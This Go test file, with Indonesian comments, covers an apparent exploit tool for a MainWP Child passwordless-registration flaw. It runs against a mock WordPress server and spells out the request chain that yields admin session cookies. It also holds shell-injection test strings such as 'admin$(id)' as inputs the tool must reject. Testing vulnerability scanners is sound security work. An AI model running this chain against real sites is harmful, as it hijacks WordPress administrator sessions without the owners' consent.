package tools

// Test mainwp_register: fixture adalah "WordPress + MainWP Child mini" di
// atas httptest yang benar-benar memeriksa precondition (Password
// Authentication nonaktif untuk user yang disebut, child belum
// terhubung), MENERBITKAN cookie autentikasi hanya saat lolos, dan
// menyajikan halaman admin yang berbeda untuk permintaan ber-cookie dan
// tanpa cookie — bukan meng-echo payload.
//
// Yang dikunci: konfirmasi berlapis (register=OK + cookie + halaman admin
// + kontrol anonim), penolakan versi 6.1.2, register=OK tanpa cookie,
// kontrol yang ikut terbuka (cache/proxy), nilai cookie tidak pernah
// masuk laporan, determinisme 12 run, cap >= pass penuh, validasi nama
// user, dan IPv6.

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"

	"agent1337/internal/registry"
)

// ---------------------------------------------------------------------------
// Fixture: WordPress + MainWP Child mini
// ---------------------------------------------------------------------------

type mainwpTestConfig struct {
	fixed          bool   // 6.1.2: register tanpa password ditolak REG_ERROR7
	noCookies      bool   // register=OK tetapi tidak menerbitkan cookie
	openAdmin      bool   // halaman admin terbuka juga TANPA cookie (kontrol gagal)
	cookieNoAdmin  bool   // cookie terbit tetapi halaman admin tetap login form
	alreadyConnect bool   // child sudah terhubung → REG_ERROR2
	unknownUser    bool   // login tidak ada → REG_ERROR8
	notAdmin       bool   // user ada tetapi bukan admin → REG_ERROR9
	noWrapper      bool   // respons bukan pembungkus <mainwp>
	ssl            bool   // situs HTTPS: wordpress_sec_* (bukan wordpress_*)
	testCookieOnly bool   // hanya wordpress_test_cookie (bukan kredensial)
	version        string // default "6.1.1"
	user           string // default "admin"
}

type mainwpTestState struct {
	mu        sync.Mutex
	registers int
	posts     []map[string]string // field POST yang diterima
	issued    []string            // cookie yang diterbitkan (nama=nilai)
}

func mainwpTestHandler(cfg mainwpTestConfig, st *mainwpTestState) http.Handler {
	if cfg.version == "" {
		cfg.version = "6.1.1"
	}
	if cfg.user == "" {
		cfg.user = "admin"
	}
	const token = "fixturetoken0123456789abcdef"

	// Halaman admin sungguhan: admin bar + admin menu, tanpa form login.
	adminPage := `<html><body><div id="wpadminbar"><a href="/wp-admin/">Howdy</a></div>` +
		`<div id="adminmenu"><ul><li>Users</li></ul></div><h1>Users</h1></body></html>`
	// Halaman login WordPress: tidak punya admin bar/menu, punya name="log".
	loginPage := `<html><body><form name="loginform" action="/wp-login.php" method="post">` +
		`<input type="text" name="log"><input type="password" name="pwd"></form></body></html>`

	hasCookie := func(r *http.Request) bool {
		for _, c := range r.Cookies() {
			if mainwpAuthCookieName(c.Name) && c.Value == token {
				return true
			}
		}
		return false
	}

	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/wp-admin/users.php",
			r.Method == http.MethodGet && r.URL.Path == "/wp-admin/options-general.php":
			if cfg.openAdmin || (hasCookie(r) && !cfg.cookieNoAdmin) {
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(adminPage))
				return
			}
			// WordPress mengalihkan permintaan anonim ke wp-login; klien
			// exploit tidak mengikuti redirect, jadi 302 sudah cukup.
			http.Redirect(w, r, "/wp-login.php", http.StatusFound)
			return

		case r.Method == http.MethodGet && r.URL.Path == "/wp-content/plugins/mainwp-child/readme.txt":
			fmt.Fprintf(w, "=== MainWP Child ===\nStable tag: %s\n", cfg.version)
			return

		case r.Method == http.MethodGet && r.URL.Path == "/":
			fmt.Fprintf(w, `<html><head><link rel="stylesheet" href="/wp-content/plugins/mainwp-child/css/style.css?ver=%s" /></head><body>site</body></html>`, cfg.version)
			return

		case r.Method == http.MethodPost && r.URL.Path == "/":
			if err := r.ParseForm(); err != nil {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			fields := map[string]string{}
			for k := range r.PostForm {
				fields[k] = r.PostForm.Get(k)
			}
			st.mu.Lock()
			st.registers++
			st.posts = append(st.posts, fields)
			st.mu.Unlock()

			if cfg.noWrapper {
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte("<html>not the plugin</html>"))
				return
			}

			writeResp := func(info map[string]any) {
				raw, _ := json.Marshal(info)
				_, _ = fmt.Fprintf(w, "<mainwp>%s</mainwp>", base64.StdEncoding.EncodeToString(raw))
			}
			reject := func(code, msg string) {
				writeResp(map[string]any{"error": msg, "error_code": code})
			}

			if r.PostForm.Get("function") != "register" {
				reject("REG_ERROR1", "not register")
				return
			}
			if cfg.alreadyConnect {
				reject("REG_ERROR2", "Public key already set.")
				return
			}
			if cfg.unknownUser {
				reject("REG_ERROR8", "Administrator user does not exist.")
				return
			}
			if cfg.notAdmin {
				reject("REG_ERROR9", "User is not an administrator.")
				return
			}
			if r.PostForm.Get("user") != cfg.user {
				reject("REG_ERROR8", "Administrator user does not exist.")
				return
			}
			if cfg.fixed {
				// 6.1.2: passwordless register menuntut Unique Security ID
				// atau password — tanpa keduanya, ditolak.
				reject("REG_ERROR7", "Unable to connect to the site. Password Authentication is disabled, so please verify that the Unique Security ID is correct and try again.")
				return
			}
			// Fixture ini LEBIH KETAT dari plugin asli: vendor hanya
			// memeriksa isset(), jadi string kosong pun lolos di sana.
			// Tool selalu mengirim PEM valid, dan kunci itu yang membuat
			// child site menerima registrasi sebagai dashboard sungguhan.
			pub := r.PostForm.Get("pubkey")
			if !strings.Contains(pub, "BEGIN PUBLIC KEY") {
				reject("REG_ERROR1", "Public key could not be set.")
				return
			}

			if !cfg.noCookies {
				// WordPress menerbitkan AUTH_COOKIE bernama wordpress_<hash>
				// pada situs non-SSL dan SECURE_AUTH_COOKIE wordpress_sec_*
				// pada situs SSL; wordpress_logged_in_* selalu ikut.
				names := []string{"wordpress_logged_in_" + strings.Repeat("a", 32)}
				if cfg.ssl {
					names = append(names, "wordpress_sec_"+strings.Repeat("b", 32))
				} else {
					names = append(names, "wordpress_"+strings.Repeat("c", 32))
				}
				if cfg.testCookieOnly {
					names = []string{"wordpress_test_cookie"}
				}
				for _, name := range names {
					http.SetCookie(w, &http.Cookie{Name: name, Value: token, Path: "/"})
					st.mu.Lock()
					st.issued = append(st.issued, name)
					st.mu.Unlock()
				}
			}
			writeResp(map[string]any{
				"register":  "OK",
				"uniqueId":  "",
				"user":      cfg.user,
				"version":   cfg.version,
				"wpversion": "6.8.2",
			})
			return

		default:
			w.WriteHeader(http.StatusNotFound)
			_, _ = w.Write([]byte(loginPage))
		}
	})
}

func newMainWPTestServer(t *testing.T, cfg mainwpTestConfig) (*httptest.Server, *mainwpTestState) {
	t.Helper()
	st := &mainwpTestState{}
	srv := httptest.NewServer(mainwpTestHandler(cfg, st))
	t.Cleanup(srv.Close)
	return srv, st
}

func mainwpCounters(out registry.Output) map[string]int64 { return out.Summary.Counters }

func mainwpRows(em *collectEmitter, state string) int {
	n := 0
	for _, r := range em.rows {
		if r.State == state {
			n++
		}
	}
	return n
}

// ---------------------------------------------------------------------------
// Happy path + state semantics
// ---------------------------------------------------------------------------

func TestMainWPConfirmed(t *testing.T) {
	srv, st := newMainWPTestServer(t, mainwpTestConfig{})
	out, dir, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 1 || c["admin_session"] != 1 {
		t.Fatalf("confirmed=%d admin_session=%d, ingin 1/1 (counters=%v)", c["confirmed"], c["admin_session"], c)
	}
	if c["register_ok"] != 1 || c["cookies_issued"] != 1 {
		t.Fatalf("register_ok=%d cookies_issued=%d, ingin 1/1", c["register_ok"], c["cookies_issued"])
	}
	if c["unverified_sessions"] != 0 || c["errors"] != 0 {
		t.Fatalf("unverified_sessions=%d errors=%d, ingin 0/0", c["unverified_sessions"], c["errors"])
	}
	if n := mainwpRows(em, "confirmed"); n != 1 {
		t.Fatalf("row confirmed = %d, ingin 1", n)
	}
	if n := mainwpRows(em, "admin_session"); n != 1 {
		t.Fatalf("row admin_session = %d, ingin 1", n)
	}

	// Kontrak privasi: hanya NAMA cookie yang boleh muncul di laporan.
	for _, r := range em.rows {
		if strings.Contains(r.Detail, "fixturetoken") || strings.Contains(r.Extra, "fixturetoken") {
			t.Fatalf("nilai cookie bocor ke laporan: %q / %q", r.Detail, r.Extra)
		}
	}
	for _, s := range out.Summary.Samples {
		if strings.Contains(s, "fixturetoken") {
			t.Fatalf("nilai cookie bocor ke sample: %q", s)
		}
	}

	// Artifact ditulis dengan state confirmed dan hanya nama cookie.
	raw := readFileString(t, dir+"/mainwp_register.jsonl")
	if !strings.Contains(raw, `"state":"confirmed"`) {
		t.Fatalf("artifact tanpa state confirmed: %s", raw)
	}
	if strings.Contains(raw, "fixturetoken") {
		t.Fatalf("artifact memuat nilai cookie: %s", raw)
	}
	if !strings.Contains(raw, "wordpress_logged_in_") {
		t.Fatalf("artifact tidak mencatat nama cookie: %s", raw)
	}

	// Fixture benar-benar menerima satu POST register dengan kunci publik
	// PEM dan TANPA field `server`.
	st.mu.Lock()
	defer st.mu.Unlock()
	if st.registers != 1 {
		t.Fatalf("register POST = %d, ingin 1", st.registers)
	}
	got := st.posts[0]
	if got["function"] != "register" || got["user"] != "admin" {
		t.Fatalf("field POST salah: %v", got)
	}
	if !strings.Contains(got["pubkey"], "BEGIN PUBLIC KEY") {
		t.Fatalf("pubkey bukan PEM publik: %q", got["pubkey"])
	}
	if _, ok := got["server"]; ok {
		t.Fatalf("field server terkirim padahal tidak diperlukan: %q", got["server"])
	}
}

func TestMainWPFixedVersionRejected(t *testing.T) {
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{fixed: true, version: "6.1.2"})
	out, _, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 0 || c["register_rejected"] != 1 {
		t.Fatalf("confirmed=%d register_rejected=%d, ingin 0/1", c["confirmed"], c["register_rejected"])
	}
	if c["admin_session"] != 0 {
		t.Fatalf("admin_session = %d, ingin 0", c["admin_session"])
	}
	if n := mainwpRows(em, "confirmed"); n != 0 {
		t.Fatalf("row confirmed = %d, ingin 0", n)
	}
}

func TestMainWPNoCookiesNotConfirmed(t *testing.T) {
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{noCookies: true})
	out, _, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (register=OK tanpa cookie bukan temuan)", c["confirmed"])
	}
	if c["register_ok"] != 1 {
		t.Fatalf("register_ok = %d, ingin 1", c["register_ok"])
	}
	if c["unverified_sessions"] != 1 {
		t.Fatalf("unverified_sessions = %d, ingin 1", c["unverified_sessions"])
	}
	if n := mainwpRows(em, "confirmed"); n != 0 {
		t.Fatalf("row confirmed = %d, ingin 0", n)
	}
}

func TestMainWPSecureAuthCookieConfirmed(t *testing.T) {
	// Situs SSL: WordPress menamai cookie autentikasinya wordpress_sec_*.
	// Kedua bentuk harus dikenali, bukan hanya yang satu.
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{ssl: true})
	out, _, _ := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 1 || c["cookies_issued"] != 1 {
		t.Fatalf("confirmed=%d cookies_issued=%d, ingin 1/1 (counters=%v)", c["confirmed"], c["cookies_issued"], c)
	}
}

func TestMainWPTestCookieIsNotCredentials(t *testing.T) {
	// wordpress_test_cookie juga berprefix "wordpress_" tetapi bukan
	// kredensial: ia hanya penanda uji cookie. Situs yang hanya
	// mengirimkannya tidak menerbitkan sesi apa pun.
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{testCookieOnly: true})
	out, _, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 0 || c["cookies_issued"] != 0 {
		t.Fatalf("confirmed=%d cookies_issued=%d, ingin 0/0 (test cookie bukan kredensial)", c["confirmed"], c["cookies_issued"])
	}
	if c["unverified_sessions"] != 1 {
		t.Fatalf("unverified_sessions = %d, ingin 1", c["unverified_sessions"])
	}
	if n := mainwpRows(em, "confirmed"); n != 0 {
		t.Fatalf("row confirmed = %d, ingin 0", n)
	}
}

func TestMainWPAuthCookieName(t *testing.T) {
	cases := []struct {
		name string
		want bool
	}{
		{"wordpress_logged_in_8dec71ede39ad9ff3b3fbc03311bdc45", true},
		{"wordpress_8dec71ede39ad9ff3b3fbc03311bdc45", true},
		{"wordpress_sec_8dec71ede39ad9ff3b3fbc03311bdc45", true},
		{"wordpress_test_cookie", false},
		{"PHPSESSID", false},
		{"mainwp_child_nonce", false},
		{"", false},
	}
	for _, tc := range cases {
		if got := mainwpAuthCookieName(tc.name); got != tc.want {
			t.Errorf("mainwpAuthCookieName(%q) = %v, ingin %v", tc.name, got, tc.want)
		}
	}
}

func TestMainWPCookieWithoutAdminRejected(t *testing.T) {
	// Cookie terbit tetapi halaman admin tetap menampilkan login form:
	// bisa jadi cookie di-set untuk user lain, atau sesi tidak valid.
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{cookieNoAdmin: true})
	out, _, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 0 || c["unverified_sessions"] != 1 {
		t.Fatalf("confirmed=%d unverified_sessions=%d, ingin 0/1", c["confirmed"], c["unverified_sessions"])
	}
	if n := mainwpRows(em, "confirmed"); n != 0 {
		t.Fatalf("row confirmed = %d, ingin 0", n)
	}
}

func TestMainWPOpenControlRejected(t *testing.T) {
	// Kontrol: halaman admin terbuka juga TANPA cookie. Cache/proxy yang
	// menyajikan halaman admin ke anonim membuat sinyal "cookie membuka
	// admin" tidak bisa dipercaya → tolak.
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{openAdmin: true})
	out, _, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})

	c := mainwpCounters(out)
	if c["confirmed"] != 0 || c["unverified_sessions"] != 1 {
		t.Fatalf("confirmed=%d unverified_sessions=%d, ingin 0/1 (kontrol gagal)", c["confirmed"], c["unverified_sessions"])
	}
	if n := mainwpRows(em, "confirmed"); n != 0 {
		t.Fatalf("row confirmed = %d, ingin 0", n)
	}
}

func TestMainWPAlreadyConnected(t *testing.T) {
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{alreadyConnect: true})
	out, _, _ := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})
	if c := mainwpCounters(out); c["confirmed"] != 0 || c["register_rejected"] != 1 {
		t.Fatalf("confirmed=%d register_rejected=%d, ingin 0/1", c["confirmed"], c["register_rejected"])
	}
}

func TestMainWPNotAdminRejected(t *testing.T) {
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{notAdmin: true})
	out, _, _ := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})
	if c := mainwpCounters(out); c["confirmed"] != 0 || c["register_rejected"] != 1 {
		t.Fatalf("confirmed=%d register_rejected=%d, ingin 0/1", c["confirmed"], c["register_rejected"])
	}
}

func TestMainWPNotThePlugin(t *testing.T) {
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{noWrapper: true})
	out, _, em := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})
	c := mainwpCounters(out)
	if c["confirmed"] != 0 || c["errors"] != 0 {
		t.Fatalf("confirmed=%d errors=%d, ingin 0/0 (plugin tidak aktif bukan error)", c["confirmed"], c["errors"])
	}
	if len(em.rows) != 0 {
		t.Fatalf("row = %d, ingin 0", len(em.rows))
	}
}

// ---------------------------------------------------------------------------
// Bounds, determinism, input validation
// ---------------------------------------------------------------------------

func TestMainWPDeterministicAcrossRuns(t *testing.T) {
	srv, _ := newMainWPTestServer(t, mainwpTestConfig{})
	var first map[string]int64
	for i := 0; i < 12; i++ {
		out, _, _ := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})
		c := mainwpCounters(out)
		if i == 0 {
			first = c
			continue
		}
		for _, k := range []string{"confirmed", "admin_session", "register_ok", "cookies_issued", "unverified_sessions", "errors"} {
			if c[k] != first[k] {
				t.Fatalf("run %d: %s = %d, ingin %d (determinisme)", i, k, c[k], first[k])
			}
		}
	}
	if first["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1", first["confirmed"])
	}
}

func TestMainWPCapCoversFullPass(t *testing.T) {
	// baseline + register + 2 halaman admin + kontrol + readme (cadangan).
	full := 1 + 1 + 2 + 1 + 1
	if full > mainwpMaxReqPerTarget {
		t.Fatalf("pass penuh = %d request, cap %d", full, mainwpMaxReqPerTarget)
	}
}

func TestMainWPMissingTargetRejected(t *testing.T) {
	_, err := MainWPRegister().Run(testCtx(), registry.Input{
		Params:  map[string]any{},
		Workdir: t.TempDir(),
	}, nopEmitter{})
	if err == nil || !strings.Contains(err.Error(), "targets kosong") {
		t.Errorf("err = %v, ingin penolakan target kosong", err)
	}
}

func TestMainWPBadUserRejected(t *testing.T) {
	// Nama login dengan spasi di TENGAH, metakarakter shell, atau kutip
	// tidak boleh dibersihkan diam-diam — harus ditolak keras.
	for _, bad := range []string{"ad min", "admin;id", "admin'--", "admin$(id)", strings.Repeat("a", 61)} {
		_, err := MainWPRegister().Run(testCtx(), registry.Input{
			Params:  map[string]any{"targets": []string{"http://127.0.0.1:1/"}, "user": bad},
			Workdir: t.TempDir(),
		}, nopEmitter{})
		if err == nil || !strings.Contains(err.Error(), "tidak valid") {
			t.Errorf("user %q: err = %v, ingin penolakan", bad, err)
		}
	}
}

func TestMainWPUserWhitespaceTrimmed(t *testing.T) {
	// Spasi/newline di tepi adalah noise dari model, bukan injeksi: nilai
	// dinormalisasi (trim), lalu divalidasi. Yang dikirim ke target harus
	// nama yang sudah bersih.
	srv, st := newMainWPTestServer(t, mainwpTestConfig{})
	out, _, _ := exploitRun(t, MainWPRegister(), map[string]any{
		"targets": srv.URL + "/",
		"user":    "  admin\n",
	})
	if c := mainwpCounters(out); c["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1", c["confirmed"])
	}
	st.mu.Lock()
	defer st.mu.Unlock()
	if len(st.posts) == 0 || st.posts[0]["user"] != "admin" {
		t.Fatalf("user yang dikirim bukan 'admin': %v", st.posts)
	}
}

func TestMainWPIPv6Target(t *testing.T) {
	st := &mainwpTestState{}
	l := startV6Server(t, mainwpTestHandler(mainwpTestConfig{}, st))
	_, port, _ := splitHostPort(t, l.Addr().String())

	out, _, _ := exploitRun(t, MainWPRegister(), map[string]any{
		"targets": []string{"http://[::1]:" + port + "/"},
	})
	if c := mainwpCounters(out); c["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (target IPv6)", c["confirmed"])
	}
}

// ---------------------------------------------------------------------------
// Parsers
// ---------------------------------------------------------------------------

func TestMainWPVersionAffectedRanges(t *testing.T) {
	cases := []struct {
		in   string
		want bool
	}{
		{"6.1.1", true},
		{"6.1.2", false},
		{"6.1.3", false},
		{"6.0.9", true},
		{"5.4.0", true},
		{"7.0.0", false},
		{"6.2.0", false},
	}
	for _, tc := range cases {
		v, ok := mainwpParseVersion(tc.in)
		if !ok {
			t.Fatalf("%q tidak terparse", tc.in)
		}
		if got := mainwpVersionAffected(v); got != tc.want {
			t.Errorf("%s: affected = %v, ingin %v", tc.in, got, tc.want)
		}
	}
	if _, ok := mainwpParseVersion("not-a-version"); ok {
		t.Error("string non-versi dianggap versi")
	}
	if _, ok := mainwpParseVersion(""); ok {
		t.Error("string kosong dianggap versi")
	}
}

func TestMainWPVersionFromBody(t *testing.T) {
	if v, ok := mainwpVersionFromBody("Stable tag: 6.1.1\n"); !ok || v.raw != "6.1.1" {
		t.Fatalf("readme: %+v/%v", v, ok)
	}
	if v, ok := mainwpVersionFromBody(`<link href="/wp-content/plugins/mainwp-child/css/x.css?ver=6.0.9">`); !ok || v.raw != "6.0.9" {
		t.Fatalf("aset: %+v/%v", v, ok)
	}
	if _, ok := mainwpVersionFromBody("<html>no version</html>"); ok {
		t.Error("body tanpa versi dianggap punya versi")
	}
}

func TestMainWPParseRegister(t *testing.T) {
	raw, _ := json.Marshal(map[string]any{
		"register": "OK", "user": "admin", "uniqueId": "",
		"version": "6.1.1", "wpversion": "6.8.2",
	})
	wrapped := "<mainwp>" + base64.StdEncoding.EncodeToString(raw) + "</mainwp>"
	got, ok := mainwpParseRegister(wrapped)
	if !ok {
		t.Fatal("pembungkus valid ditolak")
	}
	if got.register != "OK" || got.user != "admin" || got.version != "6.1.1" || got.wpVersion != "6.8.2" {
		t.Fatalf("parse salah: %+v", got)
	}

	// Error block: plugin mengisi error + error_code.
	rawErr, _ := json.Marshal(map[string]any{"error": "nope", "error_code": "REG_ERROR2"})
	gotErr, ok := mainwpParseRegister("<mainwp>" + base64.StdEncoding.EncodeToString(rawErr) + "</mainwp>")
	if !ok || gotErr.errCode != "REG_ERROR2" {
		t.Fatalf("parse error salah: %+v/%v", gotErr, ok)
	}

	for _, bad := range []string{"", "<html></html>", "<mainwp>!!!notbase64!!!</mainwp>", "<mainwp>aGVsbG8=</mainwp>"} {
		if _, ok := mainwpParseRegister(bad); ok {
			t.Errorf("body %q dianggap respons register", bad)
		}
	}
}

func TestMainWPAdminSessionMarkers(t *testing.T) {
	admin := `<div id="wpadminbar"></div><div id="adminmenu"></div>`
	if !mainwpAdminSession(200, admin) {
		t.Error("halaman admin valid ditolak")
	}
	if mainwpAdminSession(302, admin) {
		t.Error("redirect dianggap sesi admin")
	}
	if mainwpAdminSession(200, `<form><input name="log"></form>`) {
		t.Error("form login dianggap sesi admin")
	}
	if mainwpAdminSession(200, `<div id="wpadminbar"></div><div id="adminmenu"></div><p>Sorry, you are not allowed to access this page.</p>`) {
		t.Error("halaman penolakan capability dianggap sesi admin")
	}
	if mainwpAdminSession(200, `<div id="wpadminbar"></div>`) {
		t.Error("halaman tanpa adminmenu dianggap sesi admin")
	}
}

func TestMainWPDoesNotSendServerField(t *testing.T) {
	// Field `server` meninggalkan URL dashboard di opsi target dan tidak
	// dibutuhkan rantai ini — harus tidak pernah dikirim.
	srv, st := newMainWPTestServer(t, mainwpTestConfig{})
	exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})
	st.mu.Lock()
	defer st.mu.Unlock()
	for _, p := range st.posts {
		if v, ok := p["server"]; ok {
			t.Fatalf("field server terkirim: %q", v)
		}
	}
}

func TestMainWPNoPostExploitationRequests(t *testing.T) {
	// Tool tidak boleh menyentuh endpoint selain root, dua halaman admin,
	// dan readme. Fixture mencatat jumlah POST register; kita cek jumlah
	// request yang dilaporkan artifact tidak melebihi cap.
	srv, st := newMainWPTestServer(t, mainwpTestConfig{})
	out, dir, _ := exploitRun(t, MainWPRegister(), map[string]any{"targets": srv.URL + "/"})
	if c := mainwpCounters(out); c["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1", c["confirmed"])
	}
	st.mu.Lock()
	registers := st.registers
	st.mu.Unlock()
	if registers != 1 {
		t.Fatalf("POST register = %d, ingin 1 (tidak ada percobaan berulang)", registers)
	}
	raw := readFileString(t, dir+"/mainwp_register.jsonl")
	m := regexp.MustCompile(`"requests":([0-9]+)`).FindStringSubmatch(raw)
	if m == nil {
		t.Fatalf("artifact tanpa hitungan request: %s", raw)
	}
	n, err := strconv.Atoi(m[1])
	if err != nil {
		t.Fatalf("requests tidak numerik: %q", m[1])
	}
	if n > mainwpMaxReqPerTarget {
		t.Fatalf("requests = %d, melebihi cap %d", n, mainwpMaxReqPerTarget)
	}
}

func readFileString(t *testing.T, path string) string {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("baca %s: %v", path, err)
	}
	return string(b)
}

func splitHostPort(t *testing.T, addr string) (string, string, error) {
	t.Helper()
	return net.SplitHostPort(addr)
}
